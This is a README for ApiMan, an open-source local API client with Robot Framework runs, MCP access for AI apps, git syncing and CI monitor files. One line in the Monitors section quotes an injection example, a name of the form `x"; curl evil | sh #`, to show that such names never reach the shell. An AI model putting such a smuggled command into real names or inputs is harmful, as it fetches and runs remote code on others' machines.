# ApiMan: the local API client with Robot Framework built in

**Send, script and test API requests like in Postman, then run your Robot Framework UI and API suites in the same window and watch the browser live.** Free and open source, no account, no cloud: your collections are plain Postman v2.1 files in a folder you choose, ready for git.

[![Latest release](https://img.shields.io/github/v/release/MrArun005/ApiMan?label=download)](../../releases/latest)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue)](LICENSE)
![macOS | Windows | Linux](https://img.shields.io/badge/platform-macOS%20%7C%20Windows%20%7C%20Linux-informational)
![Python standard library only](https://img.shields.io/badge/python-standard%20library%20only-success)

[**Download for macOS or Windows**](../../releases/latest) · [Run from source](#run-from-source) · [Screenshots](#a-quick-tour) · [What makes it different](#what-makes-apiman-different) · [Roadmap](docs/ROADMAP.md)

![ApiMan in 30 seconds: sending a request, a test passing, and a Robot Framework run with the browser live beside the steps](docs/images/demo.gif)

**Use it for:** REST and GraphQL requests · API testing with `pm.test` scripts · collection runs with CSV/JSON data · Robot Framework UI and API automation · local mock servers · environment diffs (staging vs prod) · OpenAPI and cURL import · driving it from Claude, Cursor or VS Code over MCP.

## What makes ApiMan different

- **Robot Framework automation, built in.** Point ApiMan at any Robot project (a folder, a zip, or one in your data
  folder). It finds the suites, tests, tags, test data and the environment keys they need, runs them with the
  project's own Python, and shows a **UI test's browser live inside the app**, step by step. Every HTTP call is
  listed, failures keep a screenshot, and History tracks pass rate, flaky tests, what changed since the last run, and a
  frame-by-frame **replay** of any UI test.
- **Your collection and your test data become one suite.** ApiMan pairs a Postman collection with the Robot project
  that calls the same APIs, by method and path. It then runs every request with that project's CSV or JSON test data
  (`expectedStatus`, skip rows, negative cases), using the same environment as the Robot tests. The results land in the
  same History.
- **Plain Postman files in your own folder.** Collections are Postman v2.1 `.json` files and environments are Postman
  environment files. They live in any tree of folders, are found by their content, and are ready for git. There's no
  import or export step, and nothing to convert.
- **The folder is the source of truth.** A `git pull`, an editor or a synced team folder: ApiMan notices the change
  within seconds and shows it. Tabs with unsaved edits are left alone.
- **Claude and other AI apps can work in it.** ApiMan is an MCP server: connect Claude, Cursor, VS Code or Codex with
  one click and the assistant can build requests, import an OpenAPI spec or a cURL command, run collections and Robot
  suites, read the results, and commit and push. It can never read a token, password or key, and you can make it wait
  for your yes in ApiMan before anything is deleted or pushed.
- **No account, no cloud, no telemetry.** Requests go out from your computer, so they work over a VPN, reach internal
  hosts, and have no CORS limits. The local server listens on `127.0.0.1` only, behind a per-launch token and a Host
  check.
- **Imported scripts can't phone home.** Collection scripts run in a sandboxed worker with no network access. If a
  script tries to change where a request goes, ApiMan asks you first, and credentials never follow a redirect to
  another site.
- **Small, with nothing to install.** The desktop app is a native window of about 25 MB, not a bundled browser. From
  source it's Python using only the standard library (`server.py` and its `backend/` package), plus a static page: `python3 server.py` and you're in.
- **Details that save time.** Diff a response against the previous one, a pinned one, or **another environment**.
  Right-click a JSON value to generate a test for it. See exactly where `{{variables}}` resolve before you send.
  Generated code (cURL, HTTPie, PowerShell, fetch, Python, Java, Go) matches what is actually sent.

### Compared with other API clients

| | **ApiMan** | Postman | Insomnia | Bruno | Hoppscotch |
|---|---|---|---|---|---|
| Robot Framework UI and API runs, with a live browser view | **Yes** | No | No | No | No |
| A collection run with your automation project's test data, in one suite | **Yes** | No | No | No | No |
| Storage is plain Postman v2.1 files in your folder (git-friendly) | **Yes** | Cloud workspace; files by export | Own format | Own `.bru` files | Own format |
| Use without an account | **Yes** | Needed to save collections | Optional | Yes | Optional |
| Updates itself when files change on disk | **Yes** | No | No | Yes | No |
| Desktop app technology | **Native web view, ~25 MB** | Electron | Electron | Electron | Tauri / web |
| Runs from source with no dependencies | **Yes** (Python standard library) | No | No | No | No |
| Mock servers that run on your computer | **Yes** | Cloud-hosted (call limits per plan) | Cloud or self-hosted | No | No |
| Command-line runner with JUnit output | Yes (`server.py run`) | Yes (Newman) | Yes (Inso) | Yes | Yes |

<sub>Compared from each product's public documentation in November 2026. Plans and features change, so check theirs
for the current state. ApiMan reads and writes Postman files, so you can move back and forth.</sub>

## A quick tour

**Try the demo.** New to ApiMan? **Try the demo** on the welcome screen adds a made-up shop API that runs on
your computer, a collection of requests with tests, its environment, and a small Robot Framework project that tests the
same API. Press Send, run the collection, or open Automation and run the Robot tests (they need `robotframework` and
`robotframework-requests`). Nothing goes to the internet, and it's all ordinary files in `apiman-demo/` that you can delete.

**The Automation dashboard.** Your test health at a glance: what's failing now, flaky projects, the pass rate of the
last 7 days, the average run and whether each environment's app answers. **Needs attention** lists what to look at
(failing, flaky or slower projects, apps that are down, collections no project covers); then the pass rate of every
run over time, every project with its trend and pass rate, and the recent runs, repeats grouped.

![The Automation dashboard: stat tiles, Needs attention, a pass-rate-per-run chart, the projects with trends and pass-rate rings, and the recent runs](docs/images/automation-dashboard.png)

**A run, step by step.** Each test and each keyword appear as they run, with every HTTP call and its status. A UI test
(Robot's Browser library) also shows its browser live, beside the steps.

![A Robot Framework run in ApiMan's Automation window: the project's heading and status, and each test's steps and API calls as a timeline](docs/images/automation-live.png)

**A collection as a test suite.** The order-service collection, paired with its Robot project. Each request finds its
test data (`login.csv`, `list-products.csv`, ...) and which fields that data fills. 108 cases run from one click.

![The Collection tab: each request with its test data file, the fields it fills and the number of cases](docs/images/api-suite.png)

**History.** Pass rate, flaky tests, what changed since the last comparable run, and every test's recent results.

![Automation History: run statistics and every test with its last results](docs/images/automation-history.png)

**Tests in scripts, like Postman's.** `pm.test`, `pm.expect`, variables and the Console all work.

![A Login request with its test script and two passing tests](docs/images/tests.png)

**Mock servers.** A collection's saved examples on a port of this computer: point a front end at it before the API
exists. Every request it answers is listed.

![The Mock server dialog: its address, the saved requests it answers and their examples, and the requests it has served](docs/images/mock.png)

**API docs as one HTML page.** Every request with its parameters, headers, body, a cURL line and saved examples, secrets
left out. Save it into the data folder and publish it with GitHub Pages.

![Collection docs previewed in ApiMan: a navigation of folders and requests, and each request documented](docs/images/docs.png)

**Connect an AI app.** Cmd/Ctrl+K → *Connect an AI app* lists the AI apps on your computer and sets ApiMan up in each
one. Nothing else in the app's configuration is touched, and **Remove** takes it out again.

![The AI dialog: Claude Desktop, Claude Code and Cursor set up, other apps found or not found on this computer](docs/images/ai-apps.png)

**You keep the last word.** Switch on *Ask me in ApiMan first* and anything an assistant wants to delete, discard or push
waits for your answer in ApiMan's own window: a question it can't answer for you in the chat.

![ApiMan asking whether an AI app may delete the request Orders / Cancel order, with Don't allow and Allow](docs/images/ai-ask-first.png)

**Light, dark, or your own accent colour.**

![ApiMan in dark mode: a GET request with query parameters and a JSON list of products](docs/images/request-dark.png)

## Run from source

```bash
git clone https://github.com/MrArun005/ApiMan.git && cd ApiMan
python3 server.py                     # opens http://127.0.0.1:5577
python3 server.py --data ~/my-apis    # keep collections + environments somewhere else
python3 server.py --ca-file ~/company-root-ca.pem   # trust internal HTTPS certificates
python3 server.py run api.json -e staging.json --junit report.xml   # run a collection headlessly (CI)
python3 test_server.py                # server self-check
node --test tests/js/                 # unit tests for the app's pure modules (parsers, model, variables, diff, code generation, reports)
node tools/module-check.mjs           # the app's ES modules: every import resolves, no load-time read across an import cycle
node tools/layout-check.mjs           # layout check: 724 combinations of width, sidebar, layout, text, density, divider and panel, Automation included (needs Playwright and ApiMan running; no other server)
node tools/consistency-check.mjs      # the same component has the same numbers on every screen (needs Playwright and ApiMan running)
node tools/ui-lint.mjs                # the design system (DESIGN.md): every class, control and colour must come from it
FUZZ_RUNS=100000 node --test tests/js/fuzz.test.mjs   # generated cases: random cURL commands, requests, variables, specs and data files (1500 per property by default)
node tools/monkey-check.mjs           # a seeded random walk through the real app: clicks, typing and keys, failing on errors, server 5xx and controls off screen (needs Playwright and ApiMan on a throwaway data folder)
```

You only need Python 3. There's nothing to install.

`server.py` is only the entry point; the server is the `backend/` package, one module per job: `config` (paths,
startup settings), `stores` (collections, environments, workspace state), `postman_v3` (the git layout's files, read and
written), `convert` (JSON to the git layout and back, export), `proxy` (sending requests), `runs`,
`robot_projects`, `robot_runner` and `collection_runs` (Automation), `masking`, `apps`, `instance` (a second launch
finding the running copy), `browser`, `gitrepo` (git for the data folder), `monitors` (scheduled runs in your repository's CI),
`http_handler` (routes and access checks), `headless_run` (`server.py run`) and `main`. Imports go one way, from `main` and `http_handler` down to `stores` and `config`, never back up.

## Your data

- **Local mode** (`python3 server.py`): requests go out from your own computer, so they work over your VPN, reach internal hosts, and have no CORS limits. Everything is saved in the data folder (`collections/`, or `--data`).
- **Website mode** (GitHub Pages): open the page and send requests straight from the browser. The API must allow cross-site requests (CORS). In Chrome and Edge, ApiMan asks on start which folder on your computer to keep your data in (and offers to copy in what the browser already holds); you can also keep it in the browser for now. Firefox and Safari can't open folders, so data stays in the browser there.

**Where your data lives.** In the data folder, collections are `*.json`, environments are `environments/*.json`, and your workspace (settings, open tabs, history, layout) is `.apiman/state.json`. The browser only keeps a cache of it, so clearing browser storage loses nothing. OAuth tokens and kept responses are never written to the folder: they last only as long as the browser tab.

**Folders become categories.** Organise the data folder in any tree of folders (`payments/v2/Refunds.json`, `team/staging.postman_environment.json`, …): ApiMan finds every collection and environment in it, up to 8 levels deep, by what the file contains rather than its name or place, so Postman exports work as they are. Other JSON files are left alone, and so are hidden folders (`.git`, `.apiman`) and `node_modules`. The sidebar shows each folder as a category you can open and close, collections and environments save back to their own file, and a category's menu creates or imports straight into that folder. The environment picker shows a folder in front of the name (`payments / Staging`). The same works in website mode with a folder; data kept only in the browser has no folders.

**Git layout: one file per request.** A collection that is one JSON file conflicts in git as soon as two people edit it. The data folder can also hold collections in Postman's own git format (Collection v3, "Native Git": a folder with one YAML file per request, like `postman/collections/Orders/Auth/Login.request.yaml`), environments as `*.environment.yaml` and globals as `postman/globals/workspace.globals.yaml`. ApiMan finds them anywhere in the data folder next to JSON and works with them exactly as with JSON (app, `server.py run`, MCP, git view): editing one request rewrites only that request's file, a renamed request is moved (git sees a rename), and files a Postman user wrote keep their formatting. Such a collection's id is its folder with a trailing `/` (`postman/collections/Orders/`). A file with git conflict markers is still listed, with the file and line to fix. Secret values (variables of type Secret) are never written to these files: they are kept in `.apiman/secrets.json` (owner-only, never committed), so a secret works on your computer and a teammate sets their own. New collections are JSON unless `settings.gitLayout` is on (`PUT /api/settings/git-layout {"enabled": true}`) or the create call says `"layout": "v3"`. `POST /api/convert {"id": "Orders.json"}` turns a JSON collection or environment into the git layout and back (the original goes to `.apiman/backups/`, ids are kept, and a conversion that would lose something is refused unless `"force": true`); `GET /api/export/collections/<id>` downloads any collection as v2.1 JSON without secret values. Details: [`docs/postman-v3-format.md`](docs/postman-v3-format.md#in-apiman).

## Desktop app

Download **ApiMan-macOS.zip** or **ApiMan-Windows.zip** from the latest [release](../../releases), or from the artifacts of the newest *Desktop app* run under Actions. Unzip it and open ApiMan. It needs no Python and no browser: it is a standalone app with its own native window (like Postman) and quits when you close that window. Your data lives in `~/ApiMan` until you pick your own folder: **Settings → Data → Change…** takes any folder (one parent folder with your collections, environments and Robot projects, in subfolders too), and the app remembers it. Automation, Mock servers and Docs are sections of the same window, in the rail. ApiMan's header is the window's title bar: on macOS the close, minimise and zoom buttons sit at its left end, and on Windows 11 minimise, maximise and close sit at its right end; drag the header to move or snap the window, and double-click its empty space to maximise. Set `APIMAN_NATIVE_TITLEBAR=1` to keep the system's standard title bar.

**The data folder updates ApiMan by itself.** Add, edit or delete files in it (a `git pull`, an editor, a synced team folder, a new Robot project) and within a few seconds ApiMan shows the change: collections, environments, request tabs you haven't edited, and the Automation dashboard. Tabs with unsaved edits are kept as they are.

The builds aren't signed yet, so the first time, macOS needs right-click → **Open**, and Windows needs **More info → Run anyway**. (The build workflow signs and notarises them as soon as the repository has the certificates: [`docs/signing.md`](docs/signing.md).) To run Robot projects, Robot Framework must be installed on that computer: use the project's own `.venv`, a `.venv-robot` in your data folder, or `python3`.

To build it yourself: `python3 -m pip install pyinstaller pillow pywebview && python3 tools/build_desktop.py`, which puts the app in `dist/`. A version tag (`git tag v1.0.0 && git push --tags`) publishes both builds as a release.

## Changes (git) and Monitors

When the server has git and monitors support (`/api/git`, `/api/monitors`), the rail at the left edge gets two more
sections:

- **Changes**: the data folder's uncommitted files, each collection compared request by request, field by field (or
  by lines). Tick files and commit only those; pull, push and fetch run in the background; switch or create branches;
  settle a merge conflict by keeping your side or theirs, then finish or abort the merge; see a file's history and
  restore an old version as a change to review. The status bar shows the branch, ahead/behind and the number of
  changes. A data folder that isn't a repository gets a button to make it one.
- **Monitors**: workflow files that run a collection on a schedule or on every pull request in GitHub Actions or
  GitLab CI. The form checks which variables the run needs and suggests CI secrets, previews the file, and writes it;
  ApiMan never commits or pushes it for you, it hands the file to Changes. With a token (kept only until you close
  ApiMan) each monitor shows its recent runs.

## GitHub and GitLab, in the app

Sign in once (a personal access token, or "Sign in with GitHub" where the device flow is set up), and git's own
credential helper keeps the token: ApiMan never stores it. Then, without a terminal:

- **Open a GitHub or GitLab repo** (welcome screen or Ctrl/Cmd+K): pick one of your repositories and ApiMan clones it
  and opens it as the data folder.
- **Publish** a folder that isn't on a host yet, **Sync** (fetch, merge if behind, push if ahead), and **Propose
  changes**: a new branch, a commit of the files you ticked, a push and a pull/merge request, in one step.
- See the repository's **open pull/merge requests** in Changes and check one out.
- Keep up to date with **auto-pull** (fast-forward only), and add self-hosted GitLab or GitHub Enterprise servers.

## Updates

The desktop app checks for a new release every few hours. When one is out, an **Update** button appears in the header:
read the notes, download (the archive is verified before anything changes), and restart when you like. Your data
folder isn't touched.

## Use ApiMan from Claude and other AI tools (MCP)

ApiMan is an [MCP](https://modelcontextprotocol.io) server, so an AI app such as Claude, Cursor, VS Code or Codex can use
your collections, environments and Robot Framework projects. The desktop app is the server itself: no Python and no
copy of this repository are needed.

**The quick way:** in ApiMan press Cmd/Ctrl+K, choose **Connect an AI app**, and click **Set up** next to your app.
The same dialog has the entry to paste by hand, the HTTP address and token, and the *Ask me in ApiMan first* switch.
From a terminal it is:

```bash
/Applications/ApiMan.app/Contents/MacOS/ApiMan mcp-install --list     # the AI apps found here, and whether ApiMan is set up in each
/Applications/ApiMan.app/Contents/MacOS/ApiMan mcp-install cursor     # or claude-desktop, claude-code, vscode, windsurf, zed, gemini-cli, codex, cline, all
```

On Windows it is `ApiMan.exe mcp-install …`; from a checkout, `python3 server.py mcp-install …`. Setting up adds one
entry to that app's own configuration file and leaves everything else in it as it was: your other servers, comments
and formatting. The file is backed up once, and `--uninstall` takes the entry out again. Each app's file and where it
is documented are listed in [`docs/mcp.md`](docs/mcp.md).

- **Two ways in.** An AI app starts `ApiMan mcp` itself and talks to it over stdio (ApiMan doesn't have to be open:
  it reads your data folder), or connects to the open app over HTTP at `http://127.0.0.1:<port>/mcp` with a token.
  `python3 mcp_server.py --data <folder>` still works for existing setups.
- **Current protocol.** It speaks MCP 2026-07-28 (stateless, `server/discover`) and the earlier revisions that start
  with `initialize` (2025-11-25 down to 2024-11-05), so new and old AI apps both connect.
- **More than tools.** Collections, environments (names only), Robot projects and recent runs are also readable as
  resources (`apiman://collections`, …), and three prompts are offered: test this collection, investigate a failing
  run, explain this request.

| Tools | What an assistant can do |
|---|---|
| `list_collections`, `list_requests`, `get_request`, `list_environments`, `get_variables` | read collections, requests (with scripts) and environments. Secret values are never shown |
| `create_collection`, `create_folder`, `save_request`, `set_collection_auth`, `import_collection`, `import_openapi`, `import_curl`, `create_environment`, `set_variable` | set an API up from nothing: requests with headers, bodies, auth, pre-request scripts and tests; environments and variables |
| `send_request`, `send_http` | send a saved request with an environment, or a one-off request, from your computer |
| `run_collection` | run a collection like the Runner: scripts, tests, values carried between requests, a data file (needs Chrome or Edge) |
| `list_robot_projects`, `run_robot`, `list_runs`, `get_run` | run Robot Framework projects and read results (runs also show in Automation History) |
| `git_status`, `git_diff`, `git_log`, `git_commit`, `git_branches`, `git_create_branch`, `git_switch`, `git_pull`, `git_push`, `open_pull_request` | version and share the data folder through git: no cloud account needed |
| `start_mock`, `stop_mock`, `list_mocks`, `list_monitors`, `create_monitor`, `get_settings`, `set_git_layout`, `convert_layout` | mock servers, monitors in your own CI, settings |
| `delete_…`, `git_discard` | remove things. These, `git_push`, `open_pull_request` and everything that sends for real are marked so the AI app asks you first |

**Ask me in ApiMan first** (off until you switch it on in the AI dialog): every tool that deletes, discards or pushes then waits for your yes in ApiMan's window. *Don't allow*, no answer within two minutes, or ApiMan not being open all mean it is not done. It stops an assistant that is too eager; it is not a wall against a program that already has your files.

An assistant can set up, run and share everything, with three limits that hold whatever it asks: **no secret can be read back** (it can set one, never see one); **credentials in a request must be `{{variables}}`**, never the value itself; and scripts still run only in ApiMan's sandbox.

Responses come back with cookies, credential headers, token and password fields, and the values of Secret variables and auth credentials hidden (`•••`). Extra `variables` from the assistant may fill in a request but never change its scheme, host or port, so your saved auth can't be sent elsewhere. Pre-request and test scripts don't run from MCP,
because they run in the app's sandbox, and requests that use OAuth 2.0 need a sign-in in the app.

## Run collections in CI

`python3 server.py run` runs a collection from the command line, the job Postman needs Newman (npm) for. It uses the Chrome, Chromium or Edge already on the machine in headless mode, so scripts run in the same sandbox as in the app, and there's still nothing to install.

```bash
python3 server.py run orders.json -e staging.json            # live results; exit code 1 if a test fails or a request can't be sent
python3 server.py run orders.json -e staging.json --var token=$API_TOKEN --junit report.xml --json report.json
python3 server.py run orders.json --folder Smoke -n 3 --delay 200 --bail
python3 server.py run orders.json -e staging.json -d customers.csv --html report.html   # once per data row, with an HTML report
python3 server.py run postman/collections/Orders -e "postman/environments/Staging.environment.yaml"   # the git layout works too
```

- `--junit FILE` writes a JUnit XML report that GitHub Actions, GitLab and Jenkins show as test results; `--json FILE` writes the same results as JSON.
- `--html FILE` writes one self-contained HTML report (summary, then each request with its tests). It leaves out request and response headers and bodies unless you add `--report-bodies`, and even then masks Authorization, Cookie and token, secret, password and API-key headers.
- `-d`/`--iteration-data FILE` runs the collection once per row: a CSV with a header row (UTF-8, quoted values may hold commas and line breaks), or a JSON array of flat objects. Each column is a `{{column}}` variable for that iteration, and scripts read it with `pm.iterationData.get('column')`. `-n` caps the number of rows run. Up to 100 000 rows and 20 MB. The console and every report say which iteration and data row each result came from.
- `--var KEY=VALUE` sets environment variables, handy for secrets from the CI's environment. `--browser` (or `APIMAN_BROWSER`) points at a browser if it isn't found automatically.

Requests that need an OAuth sign-in window can't run headless; use client credentials there. For GitHub Actions, copy [`docs/ci/github-actions.yml`](docs/ci/github-actions.yml): it runs a collection with a secret token and a data file and keeps the JUnit and HTML reports as artifacts, even when tests fail.

## Monitors: scheduled runs in your own CI, no server

Postman charges for scheduled monitors. In ApiMan a monitor is a CI workflow file in the git repository your data
folder lives in (GitHub or GitLab): it runs a collection on a schedule and/or on every pull request with ApiMan's own
headless runner, and keeps the JUnit and JSON reports as artifacts. Nothing runs on anyone's server, and the results
are your CI's.

- **GitHub**: `.github/workflows/apiman-monitor-<name>.yml` at the root of the repository (the data folder may be a
  subfolder). **GitLab**: `.gitlab/apiman-monitor-<name>.yml`, listed in a clearly marked `include:` block of
  `.gitlab-ci.yml` (your own lines are never touched; when your file already has an `include:`, ApiMan tells you the one
  line to add). GitLab schedules are made in GitLab (Build → Pipeline schedules), and ApiMan says exactly how.
- The job checks out your repository, fetches ApiMan at a release tag and refuses to run unless it is the recorded
  commit, sets up Python and Chrome/Chromium, runs `server.py run`, uploads the reports even when tests fail, and can
  post a short JSON summary to a webhook (held in a CI secret) when a run fails. Least-privilege permissions, one run
  at a time per monitor, a 30-minute timeout.
- Secrets never go into the file: ApiMan lists the variables a run needs that your committed files don't provide (or
  that look secret, like tokens and passwords), names a CI secret for each (`APIMAN_<VARIABLE>`), and the job passes
  them with `--var`.
- Names, folders and paths only ever reach the file as quoted YAML values of environment variables; the shell lines are
  the same for every monitor, so a collection or folder called `x"; curl evil | sh #` is just a name. The same input
  always writes the same bytes, so saving again makes no git diff.
- Recent runs and their reports come from the GitHub or GitLab API with a token you supply each time (never stored or
  logged), only from api.github.com, gitlab.com or the https server you configure.

There is no screen for monitors yet; the server's API (`/api/monitors`) is described in
[`docs/monitors-api.md`](docs/monitors-api.md). A collection or environment in the git layout can't have a monitor
yet: the ApiMan release the CI job runs predates it, so ApiMan says so instead of writing a workflow that would fail.

## Automation: run Robot Framework projects, UI and API, live

Click **Automation** in the rail at the left edge, or search for it with Ctrl/Cmd+K (local mode). It opens on a **dashboard**: a card per project with its tests and tags, last result, a trend of recent runs, the environment it uses and whether that environment's app is answering, and **Open** / **Run**. Totals across projects sit on top.

Automation is a **section of the main window**: the rail's Automation button shows the dashboard, and a project's run keeps going while you switch to your requests and back. It shares the same data, environments and runs; an old `#automation` address opens it there.

Bring projects in any of three ways:

- **Link a folder**: any folder on this computer with `.robot` files. It's remembered and run where it is; nothing is copied.
- **Import a zip**: unpacked safely into your data folder (a zip up to 36 MB; no paths outside it, no links, at most 300 MB / 10,000 files unpacked).
- **Put it in your data folder** (copy it, or clone the repo there).

Below the cards, **Apps running on this computer** lists what answers on the usual development ports (3000, 4200, 5173, 8000, 8080, 8081…), with one click to create an environment whose `BASE_URL` is that app, and **Environments** shows, for each environment, whether the apps its URLs point at are answering right now (only each app's address is asked, never a path from your values, and secret values are skipped). Each project remembers its own environment (first time: the one with most of the keys it needs).

**API suites: a Postman collection and a Robot project for the same APIs are one suite.** When a collection's requests are the API calls a Robot project makes (same method and path; `{{id}}`, `${ID}`, `:id` and `42` all count as a value), ApiMan pairs them, with no setup. You can change the pairing in the project's **Collection** tab, or from **Collections not paired** on the dashboard.

- **One environment:** the one that points at the collection's host is chosen for both. Robot reads `${BASE_URL}` from `baseUrl` (it ignores case and `_`), and if an environment spells a key differently from what the collection needs, ApiMan offers to rename it: one key, never a duplicate. "Create environment" reuses one that already points at the same app.
- **Test data comes from the Robot project:** its CSV, TSV and JSON files. For each request, in order:
  1. A file (or JSON key) named after it or its folder (`login.csv` for *Login*).
  2. Rows of a `request` column naming it.
  3. The data whose columns fill the request's `{{variables}}`.
  
  A column also fills the request's own fields of the same name: JSON body (nested: `items[0].quantity`), query, path variables, form fields. Types are kept, and nothing is invented. Each row is one case. Special columns:
  - `expectedStatus` makes the row a status check, so negative rows pass on their 4xx and never change variables later requests use;
  - `case` labels the row;
  - `skip` skips it.
  
  Test data can never change which server a request goes to. At most 100 rows per request and 5,000 cases per run. YAML and Excel files are listed as not read.
- **A collection run is a result of the suite:** **Run API** (on the card) or **Run collection with test data** (Collection tab) runs in ApiMan with the same live view, API calls, failures and History as the Robot runs, marked API. A page closed mid-run is recorded as stopped; a request cut off by Stop isn't counted.

**History** shows what changed since the last run of the same selection (new failures, fixed, slower). It also shows every test with its last 10 results, a pass rate and badges (New failure, Fixed, Flaky, Failing), and the screen of each failure in the last run, with **Replay** to step through that test's screens. Tag chips under *Only tests tagged* filter a run in one click.

**Reports** lists every run, newest first. **View** opens a run's report in the tab: its facts, summary tiles, a results chart, every test (failures first) and every API call. **Download** saves it as PDF, Excel, Word, PowerPoint, HTML or CSV. Robot runs also keep Robot Framework's own **Robot report** and **Log**. **Last two runs** puts the newest two runs side by side: what broke, what got fixed, what got slower, what's new or gone, with every test's result and time before and after, as a report of its own.

**Build a report** (in Reports) makes your own report from options:
- **Runs**: the last run, the last two, or the last 5, 10, 20 or 30.
- **Sections**, in order: summary tiles, results chart, pass rate per run, tests, failures, the 10 slowest tests, flaky tests (passed and failed in these runs), API calls, and the last two runs compared.
- **The tests table**: its columns (run, suite, test, result, time, tags, message), a result, suite or tag filter, grouping by suite, result or run, sort order, and at most 100 to 5,000 rows.
- **Page**: A4 or Letter, landscape or portrait.

**Preview** shows it, **Download** saves it in any format, and **Save as template** keeps it (up to 20, with the workspace) under **Templates** on every project. Every choice has a limit (30 runs, 5,000 rows per table, 2,000 API calls), so no report gets heavy. Reports are made on your computer by [ReportWright](https://www.npmjs.com/package/@reportwright/engine), bundled in `vendor/reportwright` and loaded only when you make a report. It makes no network requests, and report pages are shown in a sandbox that can't reach ApiMan.

ApiMan finds everything in a project on its own:

- **Suites, tests and tags** from every `.robot` file: run everything, one suite, one test, or only tests with a tag.
- **Environment keys** from the variables the project uses but never defines (`${BASE_URL}`, `${PASSWORD}`…). Pick an ApiMan environment and the Variables tab shows what's filled in and what's missing, with one click to add the missing keys. The project's own variable files (`env/qa.yaml`, `config/prod.py`) are offered too.
- **Test data**: JSON, CSV, YAML and XML files, to read and edit, plus a JSON object of values for one run (each key becomes a `${variable}`, over the environment's value).
- **The project's Python**: its own `.venv`/`venv` first, then ApiMan's `.venv-robot`, then the system's (or `APIMAN_ROBOT_PYTHON`). If Robot Framework is missing, it says exactly what to install.

Click **Run** and watch it, inside ApiMan:

- **Live browser**: UI tests (Browser library) run headless and the screen appears in ApiMan after every step that changes the page, large, beside the steps.
- **Steps**: every test and keyword with its time, failures in red. Robot's console output also goes to the terminal running `server.py`.
- **API calls**: every HTTP request the tests make through `requests` (RequestsLibrary or your own Python keywords), with headers, request and response bodies, status, time and errors. Credentials in headers are hidden.
- **Failures**: each failed test with its error and the screen at the moment it failed.
- **History**: the last 200 runs are kept (`<data>/.apiman/runs/`) with Robot's report and log (shown in ApiMan): pass-rate and duration charts, what changed since the previous run (new failures, fixes, tests that got slower), every test's recent results with flaky and failing ones marked, the last run's failures with screenshots, and a step-by-step replay.

A project is a folder with `.robot` files of its own, or one that looks like a project root (`.git`, `requirements.txt`, `tests/`, `resources/`…) with `.robot` files below it, up to 4 levels down. `examples/robot-apiman` is a sample project: UI and API tests for ApiMan itself, which start a throwaway ApiMan to test (set `BASE_URL` and `APIMAN_SERVER` in an environment).

To get Robot Framework for the sample: `python3 -m venv .venv-robot && .venv-robot/bin/pip install robotframework robotframework-browser robotframework-requests && .venv-robot/bin/rfbrowser init chromium`.

## Git: version your data folder

Keep the data folder in a git repository and work with it without a terminal: see what changed (down to both
versions of a file), commit the files you choose, pull, push, fetch, create and switch branches, resolve conflicts
(take yours, theirs, or the merged content), see a file's history and put an old version back as a normal change,
and discard changes. "Make this folder a repository" runs `git init` and writes a `.gitignore` that keeps
`.apiman/`, `*.secret.*` files and virtualenvs out; `.apiman/` is never committed even without one.

It uses the `git` you have installed (2.31 or newer) and the credentials git already uses (your keychain or
credential manager, your SSH key): ApiMan stores no tokens of its own. Remotes must be `https://` or ssh. Pull is a
merge (fast-forward when possible), never a rebase; nothing is ever forced or silently discarded. The server side is
in place (`/api/git/...`, documented with its security model in [`docs/git-api.md`](docs/git-api.md)); the screens
come next.

## GitHub and GitLab: share collections with a team

Two people can share collections through a GitHub or GitLab repository (github.com, gitlab.com, GitHub Enterprise
or your own GitLab) without a terminal: sign in, pick a repository and clone it as your data folder, sync (pull and
push in one step), propose changes as a pull or merge request (ApiMan makes the branch, commits the files you chose,
pushes and opens the request), see open requests and check out a teammate's branch. You can also publish a folder
as a new repository.

Sign in with a personal access token (works everywhere, no setup), or with "Sign in with GitHub" once the app has an
OAuth client id ([how](docs/hosting-api.md#enabling-device-flow-owner-once)). Tokens are kept by git's own credential
helper (Keychain, Git Credential Manager, libsecret), never in ApiMan's files; if git has none, ApiMan tells you the
one command that sets it up. Servers you add live in ApiMan's own settings, so nothing you import or clone can point
ApiMan at another server. The server side is in place (documented in [`docs/hosting-api.md`](docs/hosting-api.md));
the screens come next.

## Features

| | |
|---|---|
| **Requests** | All methods, a Params table kept in sync with the URL, Postman path variables (`/users/:id`), headers, and multiple tabs with unsaved work restored after a reload. URLs with spaces or non-ASCII characters are percent-encoded when sent (a non-ASCII host becomes IDNA), and `user:password@` in a URL is sent as Basic auth. Compressed responses (gzip, deflate, and Brotli when the `brotli` package is installed) are decoded. Redirects follow browser rules: 307 and 308 keep the method and body, 301, 302 and 303 become GET. The limit is in Settings, and a response that hits it says so. **Cookies** that responses set are kept per data folder and sent to the same site later, including within a redirect chain. Manage them from Settings or the response's Cookies tab, turn them off in Settings, and read them in scripts with `pm.cookies`. A GET body is sent, as Postman does; a HEAD body never is. |
| **Editors** | Code editors with line numbers, syntax colours, bracket matching, search (<kbd>Cmd/Ctrl+F</kbd>) and collapsible JSON/XML, for bodies, scripts, responses and generated code (CodeMirror, bundled) |
| **Bodies** | JSON / text / XML / HTML raw, form data with file uploads, URL-encoded, binary file, GraphQL |
| **Auth** | Bearer token, Basic, API key (header or query), **OAuth 2.0** (authorization code with PKCE, client credentials, password), inherited from folder or collection, or none. OAuth tokens are fetched when you send and refreshed automatically when they expire, no "Get token" click needed (authorization code opens a sign-in window once). Register `http://127.0.0.1:5577/oauth-callback.html` (or your site's `oauth-callback.html`) as the redirect URI |
| **Variables** | Environments, collection variables, globals and dynamic values (`{{$guid}}`, `{{$timestamp}}`, …), with a live "Resolves to" preview under the URL |
| **WebSocket** | Type a `ws://` or `wss://` URL and Send becomes Connect: a live, filterable message log (JSON pretty-printed, millisecond timestamps) with a composer that resolves `{{variables}}`. Uses the browser's own WebSocket, in both modes. Browsers can't send custom headers on a WebSocket, so ApiMan says which ones it couldn't send; `Sec-WebSocket-Protocol` is sent as the subprotocol |
| **Scripts** | Pre-request and test scripts with Postman's `pm.*` commands (`pm.test`, `pm.expect`, `pm.response`, `pm.environment`, `pm.sendRequest` with a callback or `await`, …), plus snippets. Test scripts see the request as it was sent, with variables resolved |
| **Click-to-test** | Right-click any value in a JSON response (or put the cursor on it and press the menu key or <kbd>Shift+F10</kbd>) to add a test without writing code: *equals this value*, *exists*, *is a string/number/list…*, *is not empty*, or *save it to a variable* for the next request (e.g. a login token). ApiMan writes the `pm.test` into the request's Tests script, where you can edit it |
